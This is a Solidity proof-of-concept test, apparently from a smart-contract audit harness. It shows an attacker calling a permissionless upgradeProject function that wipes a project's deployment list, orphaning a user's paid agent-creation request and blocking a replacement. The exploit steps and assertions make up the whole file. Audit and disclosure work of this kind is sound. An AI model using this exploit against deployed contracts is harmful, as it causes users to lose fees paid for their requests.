// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L13b1_r2 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xA77AC);
    uint256 internal constant COST = 100e18;

    bytes32 internal constant PID = keccak256("project-id");
    string internal constant BASE64_PROPOSAL = "proposal";
    string internal constant SERVER_1 = "https://one.example";
    string internal constant SERVER_2 = "https://two.example";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("cond_admin_action", 1);

        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupPayment();

        uint256 balBefore = mockToken.balanceOf(USER);

        bytes32 requestId = _createFirstRequest();
        _submitProof(requestId);

        // A second request with the same projectId is impossible (setProjectId
        // requires a fresh project), so the closest reachable variant is the
        // permissionless upgradeProject reset, which orphans the live request.
        vm.prank(ATTACKER);
        blueprint.upgradeProject(PID);

        (, , bytes32[] memory list) = blueprint.getProjectInfo(PID);
        assertEq(list.length, 0, "deployment list not wiped");

        // The user cannot create a replacement request for the same project.
        vm.prank(USER);
        vm.expectRevert(bytes("projectId already exists"));
        blueprint.createAgentWithToken(PID, BASE64_PROPOSAL, WORKER, SERVER_2, address(mockToken));

        // Fee was paid for a request that is no longer linked to the project.
        assertEq(balBefore - mockToken.balanceOf(USER), COST, "fee not paid");
    }

    function _setupPayment() private {
        mockToken.mint(USER, COST * 2);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createFirstRequest() private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createAgentWithToken(PID, BASE64_PROPOSAL, WORKER, SERVER_1, address(mockToken));
    }

    function _submitProof(bytes32 requestId) private {
        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(PID, requestId, "proof");
    }
}
